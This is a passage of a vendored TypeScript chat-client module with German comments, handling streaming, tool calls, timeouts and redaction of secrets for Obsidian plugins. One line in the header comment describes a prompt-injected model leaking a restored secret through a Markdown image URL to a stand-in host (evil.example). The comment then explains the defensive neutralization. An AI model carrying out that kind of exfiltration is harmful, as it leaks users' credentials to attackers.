// vendored from obsidian-kit@0.174.0, src/obsidian/chat-client.ts — do not hand-edit; re-vendor via tools/sync-kit.sh
/** Ein Chat-Aufruf gegen `/v1/chat/completions` (OpenAI-kompatibel) — Streaming, Tool-Calls,
 *  Abbruch, Idle-Timeout, Fehlerbody, Fallback ohne Stream. Kein `obsidian`-Import: der Transport
 *  wird injiziert (`chat-transport.ts` liefert XHR und `requestUrl`), die Uhr ebenso. Damit ist
 *  der ganze Client in Node gegen einen Fake-Transport testbar.
 *
 *  Herkunft (Welle 8, 2026-09-25): Vorlage `koda-agent/src/llm/KodaChatClient.ts` — der einzige
 *  der zehn Clients im Bestand mit Tool-Call-Runden, Abbruch und Idle-Timeout. Dazu aus
 *  `vault-crews/src/core/local-llm-client.ts` und `slide-deck/src/llm-client.ts` der Fallback ohne
 *  Stream nach `StreamNetworkError`, aus `slide-deck`/`image-to-markdown` die Prüfung auf HTTP 200
 *  mit Fehlerkörper, aus `lingotuner/src/core/llm/client.ts` die Trennung „Plugin baut `params`,
 *  Client schickt sie". Die Vergleichstabelle der zehn liegt in der Auftragsnote kit-w8.
 *
 *  ── Was der Client bewusst NICHT tut ─────────────────────────────────────────────────────────
 *  **Keine Sampling-Werte.** `params` kommt vom Plugin, üblicherweise aus
 *  `resolveRequestParams(...).params` (`code-kit` `sampling-profiles`), übergangsweise aus
 *  `suppressParams`. Nur das Plugin kennt seinen Modus; ein Client mit festem `temperature`
 *  überstimmte die Tabelle still.
 *  **Kein Gesamt-Timeout als Vorgabe.** Die Frist misst Stille, nicht Dauer (REGISTRY „Der Timeout eines
 *  LLM-Streams muss ein IDLE-Timeout sein"). Wer ein Gesamtbudget braucht (unbeaufsichtigte
 *  Läufe), setzt `totalTimeoutMs`: die Frist läuft ab Aufruf und deckt den Fallback ohne Stream mit ab,
 *  das Ergebnis heißt dann `deadline` (Welle 48, E10, nach vault-crews `local-llm-client`).
 *  **Keine Anzeigetexte.** `detail` ist die Servermeldung bzw. ein technischer Kurztext; den Satz
 *  für die Nutzerin baut der Konsument aus `kind` in seiner Sprache.
 *
 *  ── Fallback ohne Stream ─────────────────────────────────────────────────────────────────────
 *  Ein XHR-Stream im Renderer sendet `Origin: app://obsidian.md`; ein lokaler Server mit
 *  Origin-Prüfung weist ihn ab, während `requestUrl` (Hauptprozess, kein Origin) durchkommt. Mit
 *  `fallbackTransport` wiederholt der Client die Anfrage nach einem `StreamNetworkError` einmal
 *  ohne Stream und bleibt danach dabei — **je Client-Instanz**. Wer den Endpunkt wechselt, erzeugt
 *  den Client neu; sonst trägt der neue Endpunkt die Weigerung des alten. Ein Netzfehler im
 *  Fallback selbst ist `network`, es gibt keine zweite Runde. Schon gestreamter Text sperrt den
 *  Fallback (er lieferte dieselben Token noch einmal).
 *
 *  ── Token-Zählung ────────────────────────────────────────────────────────────────────────────
 *  `usage` im Ergebnis sind die Zahlen der Server-Antwort in der Form von code-kit `SseUsage` (`promptTokens`,
 *  `completionTokens`, `totalTokens`, `cachedTokens`, `reasoningTokens`), gelesen von `parseSSE` — aus dem Strom (auch
 *  aus dem Schluss-Chunk mit leerem `choices`) wie aus der vollen Completion. Hat der Server nichts gezählt, fehlt das
 *  Feld; nie `0`. Im Strom schickt ein OpenAI-kompatibler Server die Zahlen in der Regel erst auf Anfrage:
 *  `includeUsage` (Default aus, weil mancher Server ein unbekanntes `stream_options` mit 400 beantwortet) sendet
 *  `stream_options: { include_usage: true }`, nur im Strom — ohne Stream stehen die Zahlen ohnehin in der Antwort.
 *  **Über Anthropic** setzt der Übersetzer in code-kit (`anthropic-wire`) die `usage` der Messages-API um (im Strom als
 *  Schluss-Chunk mit leerem `choices`, ohne Stream als `completion.usage`), auch ohne `includeUsage`.
 *
 *  ── Schwärzung (Default an, seit 0.51.0) ─────────────────────────────────────────────────────
 *  Geheimnisse im Verlauf (PEM-Blöcke, Bearer, Präfix-Tokens, AKIA) gehen nie im Klartext an den
 *  Server. `complete()` legt EINE `RedactionSession` an (code-kit `redact`) und schwärzt damit eine
 *  KOPIE der Nachrichten, bevor die Anfrage gebaut wird: String-`content` und Teile
 *  `{type:"text"}`, auch bei `role: "system"` und `"tool"`; andere Teile (`image_url`, data-URLs)
 *  bleiben unberührt. `req.messages` wird nicht verändert. Der Fallback ohne Stream nutzt dieselbe
 *  Session (kein doppeltes Zählen). Der Transport-Body trägt nur nummerierte Platzhalter
 *  (`[redacted-token-1]`).
 *
 *  **Der Rückweg ist umkehrbar:** Stream-Token (`onToken`, `onReasoning`) laufen durch
 *  `session.restorer()`, der Endtext (`content`, `reasoning`, `partial`) und `toolCalls[].arguments`
 *  durch `restore`. Der Konsument bekommt also die Originale — ein Rückschreiber (Notiz, Tool-Argument)
 *  verliert nichts. Nicht restauriert werden `detail` und `body` eines Fehlers.
 *
 *  Grenzen: (1) Formuliert das Modell einen Platzhalter um (`[redacted token 1]`, eine Übersetzung),
 *  bleibt er stehen; das Original geht nicht verloren, die Nutzerin sieht aber den Platzhalter.
 *  (2) **Restaurierter Text geht nur über Neutralisierung an einen Renderer, nie ungeprüft an das Netz
 *  oder an `fetch`:** `restore` setzt das Original überall ein, wo der Platzhalter steht; ein
 *  prompt-injiziertes Modell kann ihn in eine Bild-URL schreiben (`![x](https://evil.example/?d=[…])`).
 *  `stable-writer` neutralisiert deshalb vor dem Rendern (Bilder werden Text, `<` wird `&lt;`);
 *  eigene Render-Wege rufen `neutralizeModelMarkdown`. Ein klickbarer Link bleibt möglich — eine
 *  dokumentierte Restgrenze, kein Auto-Abfluss. (3) Auch die GESENDETEN `tool_calls[].function.arguments` (frühere Assistenten-Runden) laufen durch die Session: bekannte
 *  Originale in Roh- und JSON-escapter Form, Unbekanntes über die Muster, das Argument bleibt gültiges JSON — sonst
 *  trüge Runde 2 eines Agenten-Verlaufs das restaurierte Original im Klartext zurück zum Server. (4) Eigene Regeln
 *  dürfen keine Platzhalter treffen (siehe `redact`). (5) Ein Bearer-Treffer ersetzt den ganzen
 *  Ausdruck samt dem Wort „Bearer“. `redactions` zählt verschiedene Werte, nicht Vorkommen.
 *  `redact: false` schaltet alles ab. */
import { parseSSE, type SseUsage, type ToolCallDelta } from "../kit/sse";
import { familyFromName, isTruncated } from "../kit/sampling-profiles";
import { ThinkSplitter, type ThinkSplitResult } from "../kit/think-splitter";
import { normalizeEndpoint } from "../kit/endpoint";
import { authHeaders, EndpointInsecureError, type EndpointConfig } from "../kit/endpoint_config";
import { errorMessageFromText } from "../kit/error_body";
import { createRedactionSession, DEFAULT_REDACT_RULES, type RedactionSession, type RedactRules } from "../kit/redact";
import { realClock, type ClockPort } from "./clock";
import { isRecord } from "../kit/is-record";
import { capText, wellFormedDeep } from "../kit/text-clip";
import { normalizeModelChars } from "../kit/llm-answer";

/** Der Transport-Vertrag der Koda-Linie (koda-agent, kuro-gamification, neurovim-obsidian):
 *  schickt `body` als JSON, reicht jeden neuen Rohtext-Abschnitt an `onChunk` und löst mit dem
 *  HTTP-Status auf — **auch bei Nicht-2xx**, der Client braucht den Fehlerkörper. Abbruch über
 *  `signal` → Ablehnung mit `name === "AbortError"`; ein Netzfehler vor jeder Antwort →
 *  `name === "StreamNetworkError"` (Auslöser des Fallbacks). */
export interface SseTransport {
  postStream(
    url: string,
    body: unknown,
    headers: Record<string, string>,
    onChunk: (raw: string) => void,
    signal: AbortSignal,
  ): Promise<number>;
  /** `true`: dieser Transport folgt keiner Weiterleitung auf einen fremden Ursprung. Nur dann wiederholt der Client über ihn auch eine Anfrage, die
   *  von Haus aus ohne Stream geht (`stream: false`). Fehlt die Angabe oder ist sie `false`, bleibt es für solche Anfragen beim Netzfehler. */
  redirectSafe?(): boolean;
}

/** Eine Nachricht, wie sie auf die Leitung geht. `content` ist `unknown`, weil multimodale
 *  Nachrichten ein Array tragen (image-to-markdown). */
export interface ChatWireMessage {
  role: string;
  content: unknown;
  tool_calls?: unknown;
  tool_call_id?: string;
  name?: string;
}

/** Das erwartete JSON der Antwort, für Aufrufe im Modus `structured`: geht als `response_format: {type:"json_schema"}` raus. */
export interface ResponseSchema {
  /** JSON-Schema der Antwort. Texte darin (`enum`, `const`, `description`) werden wie die Nachrichten geschwärzt, Schlüsselnamen nicht. */
  schema: Readonly<Record<string, unknown>>;
  /** Default `"response"` (die OpenAI-Form verlangt einen Namen). */
  name?: string;
  /** Nur gesendet, wenn gesetzt. */
  strict?: boolean;
}

export interface ChatRequest {
  endpoint: EndpointConfig;
  /** Das Modell, wie es gesendet wird — nach `aliasOf`-Auflösung (`endpoint-source` `sentModel`). */
  model: string;
  messages: readonly ChatWireMessage[];
  /** Sampling- und Denk-Felder, flach in den Body gemischt. `model`, `messages`, `stream` und
   *  `tools` setzt der Client selbst; gleichnamige Schlüssel hier werden ignoriert. */
  params?: Record<string, unknown>;
  /** Setzt `response_format` (gewinnt gegen `params.response_format`). Antwortet der Server mit HTTP 400 (kein Kontext-Überlauf), geht die Anfrage
   *  EINMAL ohne `response_format` erneut raus und das Ergebnis trägt `retriedWithoutSchema`. **Das Schema ist keine Prüfung:** Server erzwingen es
   *  unterschiedlich (LM Studio ja; Ollama ignoriert ein fehlendes Schema still; der Anthropic-Transport lässt das Feld fallen), und erzwungene
   *  Antworten können inhaltlich erfunden sein. Der Aufrufer prüft den Inhalt wie ohne Schema. */
  responseSchema?: ResponseSchema;
  /** Werkzeuge in Leitungsform (`{type:"function", function:{…}}`). Leer = kein `tools`-Feld. */
  tools?: readonly unknown[];
  /** Default `true`. `false` fragt eine volle Completion ab (`stream:false`). */
  stream?: boolean;
  /** Bittet den Server im Strom um die Token-Zahlen (`stream_options: { include_usage: true }`), für `usage` im Ergebnis.
   *  Überschreibt `createChatClient({ includeUsage })`; Default aus (Kopfkommentar „Token-Zählung“). */
  includeUsage?: boolean;
  signal?: AbortSignal;
  onToken?: (text: string) => void;
  onReasoning?: (text: string) => void;
  /** Nimmt zurück, was `onToken` bisher geliefert hat: der Text war das Denken, nicht die Antwort. Feuert höchstens einmal
   *  und nur mit dem Denkkanal von Gemma 4 (`thinkChannel`), und zwar VOR dem `onToken`, das die Antwort bringt. Gemma
   *  schreibt bei `reasoning_effort: "none"` das Denken ohne Öffner in `content` und schließt es mit `<channel|>`; bis dahin
   *  ist es nicht vom Antworttext zu unterscheiden. Der Konsument verwirft, was er gesammelt und gezeigt hat (der
   *  `StableMarkdownWriter` mit `resetContent()`, ein eigener Puffer mit `text = ""`). Das Denken kommt über `onReasoning`
   *  nach, in diesem Zug vor dem Reset. Ohne diesen Callback bleibt der Denktext im angezeigten Text stehen, `content` im
   *  Ergebnis ist trotzdem sauber. */
  onContentReset?: () => void;
  /** Gemma-4-Denkkanal (`<|channel>thought\n…<channel|>`, auch ohne Öffner) aus `content` lesen. Default: aus dem Modellnamen
   *  — `familyFromName(model) === "gemma4"` für das gesendete Modell oder das, das der Server nennt. Wer die Familie anders
   *  kennt (Alias, Manager-Tabelle: `llm-connection` setzt es aus `source().family`), gibt sie hier ausdrücklich vor.
   *  `false` schaltet ab. Aus, bleibt `<channel|>` Text: ein anderes Modell kann es in einer Antwort schreiben. */
  thinkChannel?: boolean;
  /** Feuert einmal je Tool-Call, sobald sein Name feststeht — für die Statuszeile, bevor die
   *  Stille der gepufferten Argumente beginnt. */
  onToolCallHead?: (name: string) => void;
  /** Wie `content` restauriert wird: `"text"` (Default) setzt Originale roh ein; `"json"` setzt sie
   *  JSON-maskiert ein (Zeilenumbruch → `\\n`), damit ein Platzhalter in einem JSON-String — ein mehrzeiliger PEM
   *  — gültiges JSON bleibt. Für Konsumenten, die JSON aus `content` parsen. Gilt für `content` und `partial` im
   *  Ergebnis; `onToken` und `onReasoning` liefern weiter Anzeigetext, `content` ist bei `"json"` also NICHT die
   *  Verkettung der Token. */
  restoreContent?: "text" | "json";
  /** Ersetzt in der Antwort geschützte Bindestriche (U+2011) und schmale geschützte Leerzeichen (U+202F) durch `-` und Leerzeichen (code-kit `normalizeModelChars`).
   *  Für Antworten, die gelesen werden. Schreibt die App ein vorhandenes Dokument aus der Antwort zurück (Reparatur, Umschreiben, Patch), muss sie aus sein: sonst
   *  ändern sich Zeichen des Nutzers still. Default: an, außer bei `restoreContent: "json"`. Wer aus JSON neuen Text schreibt (Tags, Pfade), setzt `true`. */
  normalizeChars?: boolean;
}

export interface ToolCall { id: string; name: string; arguments: string }

/** Millisekunden aus der injizierten Uhr. `firstChunkAt` fehlt, wenn kein Byte ankam — die
 *  Zeit bis zum ersten Chunk ist die Größe, die llm-lab als `ttftMs` führt (dort „time to first
 *  token"; gemessen wird hier das erste Byte, auch wenn es Reasoning ist). */
export interface ChatTiming { startedAt: number; firstChunkAt?: number; endedAt: number }

export type ChatErrorKind = "aborted" | "timeout" | "network" | "http" | "overflow" | "truncated";

export type ChatResult =
  | {
    ok: true;
    content: string;
    reasoning: string;
    toolCalls: ToolCall[];
    finishReason?: string;
    /** Das Modell, das der SERVER nennt — kann vom gesendeten abweichen (Alias, Router). */
    model?: string;
    /** `finish_reason: "length"` mit Text — gültig, aber am Token-Limit abgeschnitten. */
    truncated: boolean;
    /** `false`, wenn die Antwort als volle Completion kam (ohne Stream oder über den Fallback). */
    streamed: boolean;
    /** Die Token-Zahlen der Server-Antwort; fehlt, wenn der Server keine geschickt hat (Kopfkommentar „Token-Zählung“). */
    usage?: SseUsage;
    timing: ChatTiming;
    /** Verschiedene Werte, die vor dem Senden geschwärzt wurden (`createChatClient` setzt es immer, 0 ohne Schwärzung). */
    redactions?: number;
    /** `true`: der Server hat `responseSchema` mit HTTP 400 abgelehnt, diese Antwort kam ohne `response_format`. */
    retriedWithoutSchema?: boolean;
  }
  | {
    ok: false;
    kind: ChatErrorKind;
    /** Servermeldung (aus dem JSON-Fehlerkörper) oder technischer Kurztext, eine Zeile. */
    detail: string;
    /** Bis zum Fehler gelieferter Text. */
    partial: string;
    reasoning: string;
    status?: number;
    /** Nur bei `timeout` und `deadline`: die abgelaufene Frist in Sekunden (auch gebrochen). */
    timeoutSeconds?: number;
    /** Roher Fehlerkörper, gekürzt auf 2048 Zeichen. */
    body?: string;
    /** Wie im Erfolgszweig, soweit bis zum Fehler angekommen (`truncated`: was das Denken verbraucht hat). */
    usage?: SseUsage;
    timing: ChatTiming;
    /** Wie im Erfolgszweig. */
    redactions?: number;
    /** Wie im Erfolgszweig. */
    retriedWithoutSchema?: boolean;
  };

export interface ChatClientOptions {
  transport: SseTransport;
  /** Transport für die Wiederholung ohne Stream nach `StreamNetworkError` (üblich:
   *  `requestUrlTransport`). Ohne ihn ist ein Netzfehler sofort `network`. */
  fallbackTransport?: SseTransport;
  clock?: ClockPort;
  /** Stille seit dem letzten Chunk, nach der abgebrochen wird. Default 120 s. */
  idleTimeoutMs?: number;
  /** Frist bis zum ERSTEN Chunk (JIT-ladende Modelle brauchen Minuten). Default = `idleTimeoutMs`. */
  firstChunkTimeoutMs?: number;
  /** Frist ab dem Kopf-Chunk eines Tool-Calls. LM Studio streamt Tool-Argumente nicht, es puffert
   *  sie: nach dem Kopf kommt kein Byte, bis alle Argumente fertig sind (llm-setup `6f75737`).
   *  Default 900 s. */
  toolCallIdleTimeoutMs?: number;
  /** Frist für eine Anfrage ohne Stream — dort gibt es kein Lebenszeichen, also ist sie die
   *  ganze Wartezeit. Default 900 s. */
  nonStreamTimeoutMs?: number;
  /** Vorgabe für `ChatRequest.includeUsage`. Default aus. */
  includeUsage?: boolean;
  /** Schwärzung vor dem Senden (Kopfkommentar). Default an mit `DEFAULT_REDACT_RULES` (Geheimnisse);
   *  `WIDE_REDACT_RULES` schwärzt mehr und gehört nur dorthin, wo die Antwort nichts Vorhandenes ersetzt oder `lostSecrets` sie vor dem Schreiben prüft;
   *  `{ rules }` ersetzt den Regelsatz (E-Mail ist Opt-in: `[...SECRET_REDACT_RULES, EMAIL_REDACT_RULE]`);
   *  `false` schaltet sie ab. */
  redact?: false | { rules?: RedactRules };
}

export interface ChatClient {
  complete(req: ChatRequest): Promise<ChatResult>;
}

export const DEFAULT_IDLE_TIMEOUT_MS = 120_000;
/** Frist bis zum ERSTEN Chunk für lokale Endpunkte: LM Studio und Ollama laden das Modell beim
 *  ersten Aufruf per JIT (Minuten bei großen Modellen oder langem Prompt), erst danach kommt ein
 *  Byte. Gemessen als drei eigene Kopien derselben Zahl in slide-deck (`llm-client.ts`),
 *  image-to-markdown (`vision_client.ts`) und vault-rag (`chat_client.ts`), die jeweils die
 *  Standardfrist von 120 s aufgehoben haben; kuro, neurovim und yijing liefen ohne sie in dieselbe
 *  Falle. `createChatClient` selbst behält `firstChunkTimeoutMs = idleTimeoutMs` als Default
 *  (der Client kennt den Endpunkt nicht); `createLlmConnection` setzt diesen Wert. */
export const JIT_FIRST_CHUNK_TIMEOUT_MS = 600_000;
export const DEFAULT_TOOL_CALL_IDLE_TIMEOUT_MS = 900_000;
export const DEFAULT_NON_STREAM_TIMEOUT_MS = 900_000;
const ERROR_BODY_CAP = 2048;
const DETAIL_CAP = 200;
// übernommen aus vault-crews/src/core/chat-response.ts (via koda-agent/src/core/llm/chat-error.ts),
// 2026-09-25 — bewusst nicht in code-kit (Kopf von error_body.ts: eigene Zählung). `prompt is too long`: Anthropic
// („prompt is too long: 213461 tokens > 200000 maximum“, Welle 23).
const OVERFLOW_RE = /context (length|window)|too many tokens|maximum context length|prompt is too long/i;
const RESERVED = new Set(["model", "messages", "stream", "tools"]);

function oneLine(s: string): string {
  return capText(s.replace(/\s+/g, " ").trim(), DETAIL_CAP);
}

function namedErrorName(e: unknown): string {
  return e instanceof Error ? e.name : "";
}

type RedactTarget = Pick<RedactionSession, "redact" | "restore">;

const PLACEHOLDER_RE = /\[redacted-[a-z0-9-]+-\d+\]/g;

function redactContent(content: unknown, session: RedactTarget): unknown {
  if (typeof content === "string") return session.redact(content);
  if (!Array.isArray(content)) return content;
  return content.map((part: unknown) =>
    isRecord(part) && part.type === "text" && typeof part.text === "string" ? { ...part, text: session.redact(part.text) } : part);
}

/** Schreibt Zeichenketten mit `\\u`- oder `\\/`-Escapes so, wie `JSON.stringify` sie schriebe (nur dann findet die Nadelsuche ein bekanntes Original). Zahlen, Leerraum und doppelte
 *  Schlüssel bleiben, wie sie sind; was kein JSON ist, bleibt unangetastet. */
function unifyEscapes(args: string): string {
  if (!args.includes("\\u") && !args.includes("\\/")) return args;
  // Zeichenkette für Zeichenkette mit einer Schleife: ein Regex legt je Zeichen einen Rücksprung ab und findet bei einigen MB still nichts mehr
  // (JavaScriptCore ab 2 MB) oder wirft (V8 ab 12 MB). Auch in kaputtem JSON, damit dort kein `\u`-Original durchgeht.
  let out = "";
  let done = 0;
  for (let start = args.indexOf('"'); start !== -1; ) {
    let end = start + 1;
    while (end < args.length && args[end] !== '"') end += args[end] === "\\" ? 2 : 1;
    if (end >= args.length) break;
    const token = args.slice(start, end + 1);
    if (token.includes("\\u") || token.includes("\\/")) {
      try { out += args.slice(done, start) + JSON.stringify(JSON.parse(token) as string); done = end + 1; } catch { /* keine gültige Zeichenkette: wörtlich lassen */ }
    }
    start = args.indexOf('"', end + 1);
  }
  return out + args.slice(done);
}

/** Argument-JSON eines gesendeten Tool-Calls: erst die BEKANNTEN Originale (Platzhalter aus den
 *  Texten dieses Aufrufs) in Roh- UND JSON-escapter Form durch ihren Platzhalter ersetzen — ein Original mit
 *  Zeilenumbruch, `"` oder `\` steht im Argument-JSON maskiert, die Rohsuche fände es nie —, dann die
 *  Muster für Unbekanntes. Das Ergebnis bleibt gültiges JSON (sonst wird es als Zeichenkette verpackt). */
function redactArguments(args: string, known: ReadonlySet<string>, session: RedactTarget): string {
  const source = unifyEscapes(args);
  const needles: Array<[string, string]> = [];
  for (const ph of known) {
    const original = session.restore(ph);
    if (original === ph || original === "") continue;
    const escaped = JSON.stringify(original).slice(1, -1);
    needles.push([escaped, ph]);
    if (escaped !== original) needles.push([original, ph]);
  }
  needles.sort((a, b) => b[0].length - a[0].length);
  let out = source;
  for (const [needle, ph] of needles) out = out.split(needle).join(ph);
  out = session.redact(out);
  try { JSON.parse(args); } catch { return out; }   // war schon kein JSON: nichts zu bewahren
  try { JSON.parse(out); return out; } catch { return JSON.stringify({ redacted: out }); }
}

function redactToolCalls(toolCalls: unknown, known: ReadonlySet<string>, session: RedactTarget): unknown {
  if (!Array.isArray(toolCalls)) return toolCalls;
  return toolCalls.map((tc: unknown) => {
    if (!isRecord(tc) || !isRecord(tc.function)) return tc;
    const args = tc.function.arguments;
    if (typeof args === "string") return { ...tc, function: { ...tc.function, arguments: redactArguments(args, known, session) } };
    if (isRecord(args)) return { ...tc, function: { ...tc.function, arguments: JSON.parse(redactArguments(JSON.stringify(args), known, session)) as unknown } };
    return tc;
  });
}

/** Schwärzt jeden Zeichenketten-Wert eines Schemas; Schlüssel bleiben. */
function redactValues(value: unknown, session: RedactTarget): unknown {
  if (typeof value === "string") return session.redact(value);
  if (Array.isArray(value)) return value.map((v: unknown) => redactValues(v, session));
  if (!isRecord(value)) return value;
  return Object.fromEntries(Object.entries(value).map(([k, v]) => [k, redactValues(v, session)]));
}

function redactWith(messages: readonly ChatWireMessage[], session: RedactTarget): ChatWireMessage[] {
  // Durchgang 1: die Texte; die ausgegebenen Platzhalter sind die bekannten Originale dieses Aufrufs.
  const known = new Set<string>();
  const texts = messages.map((m) => {
    // Werkzeug-Ergebnisse sind meist JSON-Text: dieselben Escape-Formen wie in Argumenten vereinheitlichen.
    const content = redactContent(m.role === "tool" && typeof m.content === "string" ? unifyEscapes(m.content) : m.content, session);
    const flat = typeof content === "string" ? content : JSON.stringify(content) ?? "";
    for (const ph of flat.match(PLACEHOLDER_RE) ?? []) known.add(ph);
    return content;
  });
  // Durchgang 2: gesendete Tool-Call-Argumente (Runde 2 eines Agenten-Verlaufs trägt das Original sonst im Klartext).
  return messages.map((m, i) => {
    const out: ChatWireMessage = { ...m, content: texts[i] };
    if (m.tool_calls !== undefined) out.tool_calls = redactToolCalls(m.tool_calls, known, session);
    return out;
  });
}

/** Die Schwärzung des Clients als eigene Funktion — damit eine Vorschau den GESENDETEN Text zeigen
 *  kann (image-to-markdown, vault-rag) samt Zahl für die Zeile „N Stellen geschwärzt“. Gibt Kopien
 *  zurück, die Eingabe bleibt unverändert; gleicher Wert → gleicher Platzhalter. Umfang und Grenzen
 *  wie im Kopfkommentar (Text-Teile aller Rollen und gesendete Tool-Argumente; Bildteile nicht). */
export function redactMessages<M extends ChatWireMessage>(messages: readonly M[], rules: RedactRules = DEFAULT_REDACT_RULES): { messages: M[]; count: number } {
  const session = createRedactionSession(rules);
  const out = redactWith(messages, session) as M[];
  return { messages: out, count: session.count };
}

/** Ist `text` schon der Innenteil einer JSON-Zeichenkette, mit Backslash-Folgen wie `\n`, `\"` oder `\\`? Dann stammt das Original aus einem JSON-Text und ist maskiert:
 *  ein zweites `JSON.stringify` machte aus `\n` ein `\\n` (gemessen von bunda-w27 an einem PEM-Schlüssel in einer JSON-Quelle, 2026-10-25). Ein Text ohne Backslash,
 *  Anführungszeichen und Steuerzeichen ist in beiden Fassungen gleich. Echte Zeilenumbrüche, rohe Anführungszeichen und ungültige Folgen (ein Pfad wie `C:\Users`) lassen `JSON.parse` des Körpers scheitern: nicht maskiert. **Grenze:** ein Klartext, der zufällig wie ein
 *  Körper aussieht (ein Backslash und ein `n` als Text, `a\nb`), gilt als maskiert und wird unverändert eingesetzt; die Herkunft des Originals kennt die Sitzung nicht. */
function isJsonStringBody(text: string): boolean {
  try { return typeof JSON.parse(`"${text}"`) === "string"; } catch { return false; }
}

/** Setzt Originale in einen JSON-Text ein: die Platzhalter stehen in Zeichenketten, also wird der Wert
 *  JSON-maskiert (ein PEM-Block trägt Zeilenumbrüche, rohes `restore` machte das JSON ungültig). Ein Original, das schon
 *  maskiert ist (aus einer JSON-Quelle, `isJsonStringBody`), wird unverändert eingesetzt: das Ergebnis ist bytegleich zur Quelle. */
function restoreInJson(session: RedactionSession, json: string): string {
  return json.replace(/\[redacted-[a-z0-9-]+-\d+\]/g, (ph) => {
    const original = session.restore(ph);
    if (original === ph) return ph;
    return isJsonStringBody(original) ? original : JSON.stringify(original).slice(1, -1);
  });
}

/** Nachrichten, Antwort und Denkspur in EINER Schwärzung — für ein Log, das dem Draht entsprechen soll (llm-lab):
 *  derselbe Wert hat in allen dreien denselben Platzhalter, `count` zählt verschiedene Werte. Die Nachrichten
 *  laufen zuerst (wie im Chat-Client, gleiche Nummerierung), dann Antwort und Denkspur. Eingaben bleiben unverändert;
 *  `reasoning: null` bleibt `null`. Herkunft: transmute `core/llm/lab-view.ts`, lingotuner `main.ts` (`tune`),
 *  vault-rag `ChatClient.reportToLab` — drei Kopien derselben Handgriffe um `redactMessages`. */
export function redactExchange<M extends ChatWireMessage>(
  exchange: { messages: readonly M[]; answer?: string; reasoning?: string | null },
  rules: RedactRules = DEFAULT_REDACT_RULES,
): { messages: M[]; answer: string; reasoning: string | null; count: number } {
  const session = createRedactionSession(rules);
  const messages = redactWith(exchange.messages, session) as M[];
  const answer = session.redact(exchange.answer ?? "");
  const reasoning = exchange.reasoning === undefined || exchange.reasoning === null ? null : session.redact(exchange.reasoning);
  return { messages, answer, reasoning, count: session.count };
}

class ToolCallAssembler {
  private readonly map = new Map<number, { id: string; name: string; args: string }>();
  push(d: ToolCallDelta): void {
    const e = this.map.get(d.index) ?? { id: "", name: "", args: "" };
    if (d.id !== undefined) e.id = d.id;
    if (d.name !== undefined) e.name = d.name;
    if (d.argsDelta !== undefined) e.args += d.argsDelta;
    this.map.set(d.index, e);
  }
  finish(): ToolCall[] {
    return [...this.map.entries()]
      .sort(([a], [b]) => a - b)
      .filter(([, e]) => e.name !== "")
      .map(([index, e]) => ({ id: e.id !== "" ? e.id : `call_${index}`, name: e.name, arguments: e.args }));
  }
}

/** Volle Completion (`choices[0].message`) — ohne Stream, oder wenn ein Server `stream:true`
 *  ignoriert. `null`, wenn der Körper keine Completion ist. */
function readCompletion(body: string): { content: string; reasoning: string; toolCalls: ToolCall[]; finishReason?: string; model?: string; usage?: SseUsage } | null {
  let j: unknown;
  try { j = JSON.parse(body); } catch { return null; }
  if (!isRecord(j) || !Array.isArray(j.choices)) return null;
  const c0: unknown = j.choices[0];
  if (!isRecord(c0) || !isRecord(c0.message)) return null;
  const m = c0.message;
  const reasoning = [m.reasoning_content, m.reasoning, m.thinking].find((v): v is string => typeof v === "string" && v !== "") ?? "";
  const toolCalls: ToolCall[] = [];
  if (Array.isArray(m.tool_calls)) {
    m.tool_calls.forEach((tc: unknown, i: number) => {
      if (!isRecord(tc)) return;
      const fn = isRecord(tc.function) ? tc.function : {};
      if (typeof fn.name !== "string" || fn.name === "") return;
      toolCalls.push({
        id: typeof tc.id === "string" && tc.id !== "" ? tc.id : `call_${i}`,
        name: fn.name,
        arguments: typeof fn.arguments === "string" ? fn.arguments : JSON.stringify(fn.arguments ?? {}),
      });
    });
  }
  // Die Zahlen liest `parseSSE`, damit Strom und volle Completion dieselbe Zuordnung haben (code-kit exportiert den Leser nicht einzeln).
  const usage = parseSSE(`data: ${JSON.stringify({ usage: j.usage, timings: j.timings })}\n`).usage;
  return {
    ...(usage ? { usage } : {}),
    content: typeof m.content === "string" ? m.content : "",
    reasoning,
    toolCalls,
    ...(typeof c0.finish_reason === "string" && c0.finish_reason !== "" ? { finishReason: c0.finish_reason } : {}),
    ...(typeof j.model === "string" && j.model !== "" ? { model: j.model } : {}),
  };
}

/** Mit harter Gesamtfrist je `complete()`, zusätzlich zu den Stille-Fristen. Ein eigener Typ, damit die Ergebnis-Art `deadline` nur dort auftaucht, wo die Frist gesetzt ist
 *  (ein Konsument ohne sie behält seine erschöpfenden `switch` über `ChatErrorKind`). */
export interface DeadlineChatClientOptions extends ChatClientOptions { totalTimeoutMs: number }
type ChatFailure = Extract<ChatResult, { ok: false }>;
export type DeadlineChatResult = ChatResult | (Omit<ChatFailure, "kind"> & { kind: "deadline" });
export interface DeadlineChatClient { complete(req: ChatRequest): Promise<DeadlineChatResult> }

export function createChatClient(opts: DeadlineChatClientOptions): DeadlineChatClient;
export function createChatClient(opts: ChatClientOptions): ChatClient;
export function createChatClient(opts: ChatClientOptions & { totalTimeoutMs?: number }): DeadlineChatClient {
  const clock = opts.clock ?? realClock;
  const idleMs = opts.idleTimeoutMs ?? DEFAULT_IDLE_TIMEOUT_MS;
  const firstMs = opts.firstChunkTimeoutMs ?? idleMs;
  const toolMs = opts.toolCallIdleTimeoutMs ?? DEFAULT_TOOL_CALL_IDLE_TIMEOUT_MS;
  const nonStreamMs = opts.nonStreamTimeoutMs ?? DEFAULT_NON_STREAM_TIMEOUT_MS;
  let streamRefused = false;
  /** Darf eine Anfrage über den Fallback gehen? Eine gestreamte immer; eine ohne Stream nur, wenn er Weiterleitungen prüft ({@link SseTransport.redirectSafe}). */
  const mayFallBack = (stream: boolean): boolean => stream || opts.fallbackTransport?.redirectSafe?.() === true;

  async function run(req: ChatRequest, transport: SseTransport, stream: boolean, session: RedactionSession | null): Promise<ChatResult> {
    const startedAt = clock.now();
    let firstChunkAt: number | undefined;
    const timing = (): ChatTiming => ({ startedAt, ...(firstChunkAt !== undefined ? { firstChunkAt } : {}), endedAt: clock.now() });

    let content = "";
    let reasoning = "";
    let usage: SseUsage | undefined;
    const back = (t: string): string => (session ? session.restore(t) : t);
    const backContent = (t: string): string => (session && req.restoreContent === "json" ? restoreInJson(session, t) : back(t));
    const rs = req.responseSchema;
    const sentSchema = rs && session ? redactValues(rs.schema, session) : rs?.schema;
    const redactions = session?.count ?? 0;
    const fail = (kind: ChatErrorKind, detail: string, extra: { status?: number; body?: string; timeoutSeconds?: number } = {}): ChatResult =>
